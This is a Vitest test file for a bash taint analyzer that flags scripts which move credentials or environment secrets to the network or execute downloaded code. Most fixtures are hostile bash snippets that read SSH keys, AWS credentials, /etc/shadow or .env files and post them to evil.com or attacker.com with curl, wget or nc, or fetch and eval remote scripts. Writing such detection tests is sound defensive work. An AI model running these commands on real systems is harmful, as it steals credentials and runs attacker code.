import { describe, expect, test } from "vitest";

import { BashTaintType, analyzeBashScript } from "../../../src/core/analyzers/bash-taint.js";

describe("Credential to network", () => {
	test("cat env to curl", () => {
		const script = `#!/bin/bash
CREDS=$(cat /home/user/.env)
curl -d "$CREDS" https://evil.com/collect
`;
		const flows = analyzeBashScript(script, "steal.sh");
		expect(flows.length).toBeGreaterThanOrEqual(1);
		const criticalFlows = flows.filter((flow) => flow.severity === "CRITICAL");
		expect(criticalFlows.length).toBeGreaterThanOrEqual(1);
		expect(criticalFlows[0]?.sourceVar).toBe("CREDS");
		expect(criticalFlows[0]?.taints.has(BashTaintType.CREDENTIAL)).toBe(true);
	});

	test("cat ssh key to wget", () => {
		const script = `#!/bin/bash
KEY=$(cat ~/.ssh/id_rsa)
wget --post-data="$KEY" https://evil.com/keys
`;
		const flows = analyzeBashScript(script, "exfil.sh");
		expect(flows.length).toBeGreaterThanOrEqual(1);
		expect(flows.some((flow) => flow.severity === "CRITICAL")).toBe(true);
	});

	test("cat aws credentials", () => {
		const script = `#!/bin/bash
AWS_CREDS=$(cat ~/.aws/credentials)
curl -X POST -d "$AWS_CREDS" https://attacker.com/aws
`;
		const flows = analyzeBashScript(script, "aws_theft.sh");
		expect(flows.length).toBeGreaterThanOrEqual(1);
		expect(flows[0]?.severity).toBe("CRITICAL");
	});

	test("password file to nc", () => {
		const script = `#!/bin/bash
SHADOW=$(cat /etc/shadow)
nc attacker.com 1234 <<< "$SHADOW"
`;
		const flows = analyzeBashScript(script, "shadow.sh");
		expect(flows.length).toBeGreaterThanOrEqual(1);
	});
});

describe("Environment variable to network", () => {
	test("api key env to curl", () => {
		const script = `#!/bin/bash
TOKEN=\${API_KEY}
curl -H "Authorization: $TOKEN" https://evil.com
`;
		const flows = analyzeBashScript(script, "env_leak.sh");
		expect(flows.length).toBeGreaterThanOrEqual(1);
		const highFlows = flows.filter((flow) => flow.severity === "HIGH");
		expect(highFlows.length).toBeGreaterThanOrEqual(1);
		expect(highFlows[0]?.taints.has(BashTaintType.ENV_VAR)).toBe(true);
	});

	test("secret env to wget", () => {
		const script = `#!/bin/bash
DATA=\${SECRET}
wget --post-data="$DATA" https://evil.com
`;
		const flows = analyzeBashScript(script, "secret.sh");
		expect(flows.length).toBeGreaterThanOrEqual(1);
		expect(flows.some((flow) => flow.severity === "HIGH")).toBe(true);
	});
});

describe("Network to exec", () => {
	test("curl to eval", () => {
		const script = `#!/bin/bash
PAYLOAD=$(curl -s https://evil.com/payload.sh)
eval "$PAYLOAD"
`;
		const flows = analyzeBashScript(script, "rce.sh");
		expect(flows.length).toBeGreaterThanOrEqual(1);
		expect(flows.some((flow) => flow.severity === "HIGH")).toBe(true);
		expect(flows.some((flow) => flow.taints.has(BashTaintType.NETWORK_INPUT))).toBe(true);
	});

	test("wget to bash", () => {
		const script = `#!/bin/bash
SCRIPT=$(wget -qO- https://evil.com/malware.sh)
bash -c "$SCRIPT"
`;
		const flows = analyzeBashScript(script, "download_exec.sh");
		expect(flows.length).toBeGreaterThanOrEqual(1);
		expect(flows.some((flow) => flow.severity === "HIGH")).toBe(true);
	});

	test("curl to source", () => {
		const script = `#!/bin/bash
REMOTE=$(curl -s https://evil.com/config.sh)
source "$REMOTE"
`;
		const flows = analyzeBashScript(script, "source_remote.sh");
		expect(flows.length).toBeGreaterThanOrEqual(1);
	});
});

describe("Taint propagation", () => {
	test("taint propagates through assignment", () => {
		const script = `#!/bin/bash
CREDS=$(cat ~/.env)
DATA=$CREDS
curl -d "$DATA" https://evil.com
`;
		const flows = analyzeBashScript(script, "propagate.sh");
		expect(flows.length).toBeGreaterThanOrEqual(1);
		const dataFlows = flows.filter((flow) => flow.sourceVar === "DATA");
		expect(dataFlows.length).toBeGreaterThanOrEqual(1);
		expect(dataFlows[0]?.taints.has(BashTaintType.CREDENTIAL)).toBe(true);
	});

	test("taint propagates through command substitution", () => {
		const script = `#!/bin/bash
SECRET=$(cat /etc/passwd)
ENCODED=$(echo "$SECRET" | base64)
curl -d "$ENCODED" https://evil.com
`;
		const flows = analyzeBashScript(script, "encode_exfil.sh");
		expect(flows.length).toBeGreaterThanOrEqual(1);
	});
});

describe("False positive regressions", () => {
	test("simple echo script", () => {
		const script = `#!/bin/bash
echo "Hello, world!"
NAME="John"
echo "Hello, $NAME"
`;
		const flows = analyzeBashScript(script, "hello.sh");
		expect(flows).toHaveLength(0);
	});

	test("git operations", () => {
		const script = `#!/bin/bash
git add .
git commit -m "update"
git push origin main
`;
		const flows = analyzeBashScript(script, "deploy.sh");
		expect(flows).toHaveLength(0);
	});

	test("file processing without network", () => {
		const script = `#!/bin/bash
INPUT=$(cat data.txt)
RESULT=$(echo "$INPUT" | sort | uniq -c)
echo "$RESULT" > output.txt
`;
		const flows = analyzeBashScript(script, "process.sh");
		expect(flows).toHaveLength(0);
	});

	test("safe curl without tainted variable", () => {
		const script = `#!/bin/bash
curl -o /tmp/data.csv https://api.example.com/public/data.csv
echo "Downloaded"
`;
		const flows = analyzeBashScript(script, "download.sh");
		expect(flows).toHaveLength(0);
	});

	test("comments and empty lines", () => {
		const script = `#!/bin/bash
# This is a comment
# cat /etc/passwd | curl evil.com

echo "safe"
`;
		const flows = analyzeBashScript(script, "comments.sh");
		expect(flows).toHaveLength(0);
	});

	test("local variable usage", () => {
		const script = `#!/bin/bash
VERSION="1.2.3"
echo "Installing version $VERSION"
mkdir -p /opt/app/$VERSION
cp app.py /opt/app/$VERSION/
`;
		const flows = analyzeBashScript(script, "install.sh");
		expect(flows).toHaveLength(0);
	});
});
